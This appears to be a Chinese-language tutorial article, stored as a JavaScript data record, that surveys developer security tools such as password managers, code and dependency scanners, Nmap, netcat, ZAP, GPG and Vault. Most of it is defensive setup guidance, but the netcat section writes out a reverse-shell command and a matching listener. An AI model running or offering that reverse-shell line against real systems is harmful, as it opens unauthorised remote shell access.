            {
                id: 1614,
                title: '安全工具下载合集',
                summary: '开发者安全工具大全：密码管理、代码扫描、依赖安全、网络扫描、身份认证、加密解密等必备安全工具。',
                content: `# 安全工具下载合集

## 🎯 学习目标
- 了解开发者常用的安全工具分类与选型
- 掌握密码管理工具的使用方法
- 学会使用代码扫描工具发现安全漏洞
- 理解依赖安全扫描的重要性
- 掌握网络安全扫描与渗透测试基础工具
- 了解容器安全与云安全防护工具

## 📋 安全工具生态总览

### 工具分类
| 类别 | 工具 | 用途 | 推荐指数 |
|------|------|------|----------|
| 密码管理 | 1Password | 跨平台密码管理 | ⭐⭐⭐⭐⭐ |
| 密码管理 | Bitwarden | 开源免费密码管理 | ⭐⭐⭐⭐⭐ |
| 密码管理 | KeePass | 本地密码管理 | ⭐⭐⭐⭐ |
| 代码安全 | SonarQube | 代码质量与安全 | ⭐⭐⭐⭐⭐ |
| 代码安全 | Semgrep | 静态分析 | ⭐⭐⭐⭐⭐ |
| 代码安全 | Bandit | Python 安全扫描 | ⭐⭐⭐⭐ |
| 依赖安全 | OWASP Dependency-Check | 依赖漏洞扫描 | ⭐⭐⭐⭐⭐ |
| 依赖安全 | Snyk | 依赖与容器安全 | ⭐⭐⭐⭐⭐ |
| 依赖安全 | npm audit | Node.js 依赖审计 | ⭐⭐⭐⭐ |
| 网络扫描 | Nmap | 端口扫描 | ⭐⭐⭐⭐⭐ |
| 网络扫描 | Masscan | 高速端口扫描 | ⭐⭐⭐⭐ |
| Web 安全 | OWASP ZAP | Web 应用安全测试 | ⭐⭐⭐⭐⭐ |
| Web 安全 | Burp Suite | Web 渗透测试 | ⭐⭐⭐⭐⭐ |
| 加密解密 | Gpg4win/GPG | 文件加密 | ⭐⭐⭐⭐⭐ |
| 加密解密 | OpenSSL | SSL/TLS 工具 | ⭐⭐⭐⭐ |
| 身份认证 | Google Authenticator | 两步验证 | ⭐⭐⭐⭐⭐ |
| 身份认证 | 1Password 2FA | 两步验证 | ⭐⭐⭐⭐ |
| 容器安全 | Trivy | 容器镜像扫描 | ⭐⭐⭐⭐⭐ |
| 容器安全 | Clair | 容器漏洞扫描 | ⭐⭐⭐⭐ |
| 云安全 | Scout Suite | 云安全审计 | ⭐⭐⭐⭐⭐ |
| 密钥管理 | HashiCorp Vault | 密钥与凭证管理 | ⭐⭐⭐⭐⭐ |

## 🔐 密码管理工具

### Bitwarden（推荐，开源免费）

#### 特点
- 开源免费，可自托管
- 跨平台（Windows/macOS/Linux/iOS/Android）
- 浏览器插件支持
- 端到端加密
- 支持两步验证
- 无限密码存储（免费版）

#### 安装
\`\`\`bash
# 桌面端
# 访问 bitwarden.com/download 下载

# 浏览器插件
# Chrome: chrome.google.com/webstore/detail/bitwarden
# Firefox: addons.mozilla.org/firefox/addon/bitwarden

# 移动端
# App Store / Google Play

# 命令行
npm install -g @bitwarden/cli

# 自托管（可选）
# 访问 github.com/bitwarden/self-host
\`\`\`

#### 使用指南
1. 注册账号（邮箱 + 主密码）
2. 下载并安装客户端
3. 登录并创建保险库
4. 添加密码条目
5. 安装浏览器插件自动填充
6. 启用两步验证（2FA）

#### bw 命令行使用
\`\`\`bash
# 登录
bw login your@email.com

# 设置主密码
export BW_SESSION="..."

# 添加密码
bw create item \\
    --login \\
    --name "GitHub" \\
    --username "user" \\
    --password "strongpass123"

# 列出所有密码
bw list items

# 搜索密码
bw list items --search "github"

# 获取密码
bw get password "GitHub"

# 生成强密码
bw generate --length 32 --upper --lower --number --special

# 导出
bw export --output ./export.json --format json

# 锁定保险库
bw lock
\`\`\`

### 1Password（商业推荐）
#### 特点
- 最流行的密码管理器之一
- 团队协作功能强大
- 旅行模式（旅行时临时访问）
- 高级安全保护
- 支持硬件密钥（YubiKey）

#### 安装
1. 访问 1password.com 下载
2. 订阅账号（个人/家庭/团队）
3. 安装浏览器扩展
4. 配置自动填充

### KeePass（本地安全）
#### 特点
- 完全本地存储
- 开源免费
- 无云服务
- 适合隐私敏感用户

#### 安装
\`\`\`bash
# Windows
# 访问 keepass.info 下载

# macOS
brew install --cask keepassxc

# Linux (Ubuntu)
sudo apt install -y keepassxc
\`\`\`

### 密码安全实践
\`\`\`bash
# 使用命令行生成强密码
# Linux/macOS
openssl rand -base64 32
# 或
python3 -c "import secrets; print(secrets.token_urlsafe(32))"

# 密码长度建议：
# - 普通账户：12+ 位
# - 重要账户：16+ 位
# - 密钥/证书：32+ 位

# 密码组成：
# 大写 + 小写 + 数字 + 特殊字符
# 避免使用常见模式
\`\`\`

## 🔍 代码安全扫描

### SonarQube（代码质量 + 安全）

#### 安装
\`\`\`bash
# Docker 方式（推荐）
docker run -d \\
    --name sonarqube \\
    -p 9000:9000 \\
    -v sonar-data:/opt/sonarqube/data \\
    sonarqube:community

# 访问
# http://localhost:9000
# 默认账号：admin / admin
\`\`\`

#### 集成到项目
\`\`\`bash
# Maven 项目
mvn sonar:sonar \\
    -Dsonar.host.url=http://localhost:9000 \\
    -Dsonar.login=sqp_xxx \\
    -Dsonar.projectKey=myproject

# Gradle 项目
# build.gradle 添加：
# plugins { id 'sonar' }
# sonar { properties { ... } }

# 其他语言通用
sonar-scanner \\
    -Dsonar.projectKey=myproject \\
    -Dsonar.host.url=http://localhost:9000 \\
    -Dsonar.login=sqp_xxx
\`\`\`

### Semgrep（轻量静态分析）
\`\`\`bash
# 安装
pip install semgrep

# 扫描项目
semgrep --config auto .

# 使用官方规则集
semgrep --config=p/owasp-top-ten .
semgrep --config=p/bandit .
semgrep --config=p/sonarjs .

# 自定义规则
# 创建 rules.yaml
semgrep --config rules.yaml .

# 在 CI 中使用
semgrep --config auto --json -o semgrep-results.json .
\`\`\`

#### Semgrep 自定义规则示例
\`\`\`yaml
# rules.yaml
rules:
  - id: no-eval
    pattern: eval($X)
    message: 避免使用 eval()
    languages: [python]
    severity: WARNING
    
  - id: no-hardcoded-password
    patterns:
      - pattern: $VAR = "password"
      - pattern: $VAR = "secret"
    message: 不要硬编码密码
    languages: [python, javascript]
    severity: ERROR
\`\`\`

### Bandit（Python 专用）
\`\`\`bash
# 安装
pip install bandit

# 扫描
bandit -r myproject/
bandit -r myproject/ -f json -o results.json

# 详细级别
bandit -r myproject/ -ll  # 仅报告高严重度

# CI 集成
bandit -r myproject/ -ll -f sarif -o sarif-report.json
\`\`\`

## 📦 依赖安全扫描

### npm audit（Node.js）
\`\`\`bash
# 扫描依赖漏洞
npm audit

# 详细信息
npm audit detail

# 修复漏洞
npm audit fix
npm audit fix --force  # 可能有破坏性变更

# 在 CI 中使用
npm audit --audit-level=high  # 仅 high 及以上
\`\`\`

### OWASP Dependency-Check（通用）
\`\`\`bash
# 安装
# 访问owasp.org/www-project-dependency-check下载

# Maven 插件
# pom.xml 添加：
# <plugin>
#   <groupId>org.owasp</groupId>
#   <artifactId>dependency-check-maven</artifactId>
#   <version>9.0.9</version>
#   <configuration>
#     <failBuildOnCVSS>7</failBuildOnCVSS>
#   </configuration>
# </plugin>

# 命令行
dependency-check -f pom.xml -o report/
\`\`\`

### Snyk（依赖 + 容器）
\`\`\`bash
# 安装
npm install -g snyk
# 注册账号
snyk auth

# 扫描依赖
snyk test

# 监控项目
snyk monitor

# 修复
snyk fix

# 容器扫描
snyk container test nginx:latest

#  IaC 扫描
snyk iac test
\`\`\`

### pip-audit（Python）
\`\`\`bash
# 安装
pip install pip-audit

# 扫描
pip-audit

# 检查 requirements.txt
pip-audit -r requirements.txt

# 导出报告
pip-audit -f json -o report.json
\`\`\`

### Trivy（容器 + 文件系统）
\`\`\`bash
# 安装
# macOS
brew install aquasecurity/trivy/trivy

# Linux
curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh

# 扫描容器镜像
trivy image nginx:latest
trivy image --severity CRITICAL,HIGH nginx:latest

# 扫描文件系统
trivy fs /path/to/project

# 扫描配置文件
trivy config ./

# 在 CI 中使用
trivy image --exit-code 1 --severity CRITICAL nginx:latest
\`\`\`

## 🌐 网络安全工具

### Nmap（端口扫描）
\`\`\`bash
# 安装
# macOS
brew install nmap
# Linux
sudo apt install -y nmap

# 基础扫描
nmap 192.168.1.1
nmap 192.168.1.0/24  # 整个子网

# 常用扫描类型
nmap -sS 192.168.1.1       # TCP SYN 扫描
nmap -sT 192.168.1.1       # TCP 全连接扫描
nmap -sU 192.168.1.1       # UDP 扫描
nmap -sA 192.168.1.1       # ACK 扫描
nmap -sW 192.168.1.1       # 窗口扫描

# 指定端口
nmap -p 80,443,8080 192.168.1.1
nmap -p 1-10000 192.168.1.1
nmap --top-ports 100 192.168.1.1

# 服务/版本检测
nmap -sV 192.168.1.1

# 操作系统检测
nmap -O 192.168.1.1

# 综合扫描
nmap -A 192.168.1.1
nmap -sS -sV -O -p- 192.168.1.1

# 输出
nmap -oN scan.txt 192.168.1.1
nmap -oX scan.xml 192.168.1.1
\`\`\`

### Masscan（高速端口扫描）
\`\`\`bash
# 安装
git clone https://github.com/robertdavidgraham/masscan
cd masscan && make

# 使用
masscan -p80,443,8080 192.168.1.0/24 --rate=1000
masscan -p1-65535 10.0.0.0/8 --rate=10000
\`\`\`

### netcat（网络瑞士军刀）
\`\`\`bash
# 端口扫描
nc -zv 192.168.1.1 80
nc -zv 192.168.1.1 20-25

# 端口监听
nc -lvp 4444

# 文件传输
nc -lvp 8888 < file.txt  # 接收端
nc 192.168.1.100 8888 > file.txt  # 发送端

# Banner 获取
nc 192.168.1.1 80
# 发送: HEAD / HTTP/1.0

# 反弹 Shell
nc -e /bin/bash 192.168.1.100 4444
\`\`\`

## 🌐 Web 安全工具

### OWASP ZAP（Web 应用安全测试）
\`\`\`bash
# 安装
# 访问 zaproxy.org 下载
# 或 Docker
docker run -u zap -p 8080:8080 owasp/zap2docker-stable

# 核心功能
# - 主动扫描
# - 被动扫描
# - Spider 爬虫
# - 模糊测试
# - 会话管理

# 扫描命令行
zap-cli quick-scan --self-contained -r report.html http://target.com
zap-cli active-scan http://target.com

# API 扫描
zap-api-scan.py -t openapi.json -f report.html
\`\`\`

### Burp Suite（专业渗透测试）
#### 特点
- 最流行的 Web 渗透测试工具
- 拦截代理
- 插件生态丰富
- 社区版免费

#### 安装
1. 访问 portswigger.net/burp 下载
2. 配置浏览器代理指向 127.0.0.1:8080
3. 开始使用

#### 核心模块
| 模块 | 功能 |
|------|------|
| Proxy | 拦截修改请求/响应 |
| Intruder | 暴力破解/模糊测试 |
| Repeater | 重放请求 |
| Spider | 爬虫 |
| Decoder | 编解码 |
| Comparer | 比较 |
| Extender | 插件管理 |
| Organizer | 组织测试流程 |

## 🔐 加密解密工具

### GPG（GNU Privacy Guard）
\`\`\`bash
# 安装
# macOS
brew install gnupg
# Linux
sudo apt install -y gnupg

# 生成密钥
gpg --gen-key
gpg --expert --full-generate-key  # 高级选项

# 列出密钥
gpg --list-keys
gpg --list-secret-keys

# 导出公钥
gpg --export -a user@email.com > public.key

# 导入公钥
gpg --import public.key

# 加密文件
gpg --encrypt --recipient user@email.com file.txt
gpg --encrypt --symmetric --cipher-algo AES256 file.txt

# 解密文件
gpg --decrypt file.txt.gpg

# 签名文件
gpg --sign file.txt
gpg --clearsign file.txt

# 验证签名
gpg --verify file.txt.asc

# 撤销密钥
gpg --gen-revoke user@email.com

# 常用配置
# ~/.gnupg/gpg.conf
# personal-digest-preference SHA512
# personal-cipher-preference AES256
# default-key user@email.com
\`\`\`

### OpenSSL
\`\`\`bash
# 安装（通常系统自带）
openssl version

# 生成密钥对
openssl genrsa -out private.key 2048
openssl rsa -in private.key -pubout -out public.key

# 证书
openssl req -new -x509 -key private.key -out cert.pem -days 365
openssl x509 -in cert.pem -text -noout

# 加密解密
openssl enc -aes-256-cbc -salt -in file.txt -out file.enc
openssl enc -d -aes-256-cbc -in file.enc -out file.txt

# 哈希
openssl dgst -sha256 file.txt
openssl dgst -md5 file.txt

# 测试 SSL
openssl s_client -connect example.com:443
\`\`\`

## 🛡️ 身份认证工具

### 两步验证（2FA）
| 工具 | 类型 | 说明 |
|------|------|------|
| Google Authenticator | TOTP | 最流行 |
| Microsoft Authenticator | TOTP + 推送 | 微软生态 |
| 1Password | 密码 + 2FA | 一体化 |
| Authy | 多设备同步 | 跨平台 |
| YubiKey | 硬件密钥 | 最安全 |
| Duo Security | 推送 + 短信 | 企业级 |

### TOTP 原理
基于时间的一次性密码（Time-based One-Time Password）
- 每 30 秒生成新的 6 位验证码
- 客户端和服务器共享密钥
- 无需网络连接

### 设置 2FA
1. 下载认证器 App
2. 在服务中启用 2FA
3. 扫描 QR 码或手动输入密钥
4. 输入验证码验证
5. 保存恢复码

## 🏗️ 密钥管理

### HashiCorp Vault
\`\`\`bash
# Docker 方式
docker run -d \\
    --name vault \\
    -p 8200:8200 \\
    -e 'VAULT_DEV_ROOT_TOKEN_ID=myroot' \\
    hashicorp/vault

# 访问
# http://localhost:8200

# CLI 操作
vault login root
vault kv put secret/myapp password=secret123
vault kv get secret/myapp
vault kv delete secret/myapp
\`\`\`

### AWS Secrets Manager
\`\`\`bash
# 创建密钥
aws secretsmanager create-secret \\
    --name myapp/db-password \\
    --secret-string '{"username":"admin","password":"secret"}'

# 获取密钥
aws secretsmanager get-secret-value --secret-id myapp/db-password

# Python SDK
import boto3
client = boto3.client('secretsmanager')
response = client.get_secret_value(SecretId='myapp/db-password')
secret = response['SecretString']
\`\`\`

## 🛡️ 安全实践检查清单

### 密码安全
- [ ] 使用密码管理器
- [ ] 每个账户使用唯一强密码
- [ ] 启用两步验证（2FA）
- [ ] 定期更新重要密码
- [ ] 不在代码中硬编码密码

### 代码安全
- [ ] 使用静态代码分析工具
- [ ] 定期扫描依赖漏洞
- [ ] 不在代码中存储密钥
- [ ] 编写安全的代码（输入验证、参数化查询）
- [ ] 进行代码审查

### 网络安全
- [ ] 使用 HTTPS
- [ ] 定期扫描端口
- [ ] 关闭不必要的端口
- [ ] 使用防火墙
- [ ] VPN 远程访问

### 容器安全
- [ ] 使用 Trivy 扫描镜像
- [ ] 使用最小权限运行容器
- [ ] 定期更新基础镜像
- [ ] 不在镜像中存储密钥
- [ ] 使用只读文件系统

### 数据安全
- [ ] 敏感数据加密存储
- [ ] 定期备份数据
- [ ] 备份加密存储
- [ ] 数据脱敏
- [ ] 制定灾难恢复计划

## ⚠️ 常见安全威胁与防护

### OWASP Top 10
| 排名 | 威胁 | 防护措施 |
|------|------|----------|
| A01 | 权限控制失效 | RBAC、最小权限、会话管理 |
| A02 | 加密机制失效 | TLS、加密存储、密钥管理 |
| A03 | 注入攻击 | 参数化查询、输入验证、ORM |
| A04 | 不安全设计 | 安全设计模式、威胁建模 |
| A05 | 安全配置错误 | 加固配置、定期审计 |
| A06 | 易受攻击的组件 | 定期更新、漏洞扫描 |
| A07 | 身份识别和认证失败 | 多因素认证、安全会话 |
| A08 | 软件和数据完整性失效 | 代码签名、CI/CD 安全 |
| A09 | 安全日志和监控失效 | 日志记录、告警、审计 |
| A10 | 服务器端请求伪造 | 输入验证、网络隔离 |

### 开发安全最佳实践
1. **安全设计** — 威胁建模、STRIDE 模型
2. **安全编码** — 输入验证、输出编码、参数化查询
3. **安全测试** — SAST/DAST/渗透测试
4. **安全部署** — HTTPS、密钥管理、最小权限
5. **安全运维** — 日志监控、漏洞管理、应急响应

## ✅ 配置检查清单
- [ ] 已安装密码管理器（Bitwarden/1Password）
- [ ] 所有重要账户已启用 2FA
- [ ] 代码仓库已集成静态分析（SonarQube/Semgrep）
- [ ] CI/CD 已配置依赖安全扫描
- [ ] Docker 镜像已配置 Trivy 扫描
- [ ] 网络端口定期扫描
- [ ] 密钥/密码使用 Vault 或云服务管理
- [ ] 敏感数据加密存储
- [ ] 数据定期备份且加密
- [ ] 了解 OWASP Top 10

## 🎯 练习任务
1. 使用 Bitwarden 管理所有开发相关账户密码
2. 为 GitHub、GitLab 等账户启用两步验证
3. 在项目中集成 Semgrep 或 Bandit，扫描安全漏洞
4. 使用 Trivy 扫描 Docker 镜像，修复发现的漏洞
5. 使用 GPG 对文件进行加密和签名
6. 用 Nmap 扫描本地网络，识别所有开放端口
7. 配置 HashiCorp Vault，实现密钥的集中管理`,
                difficulty: 2,
                status: 'PUBLISHED',
                categoryId: 5,
                tagIds: [37, 103, 165],
                createdAt: Date.now() - 10 * 86400000,
                updatedAt: Date.now() - 10 * 86400000
            },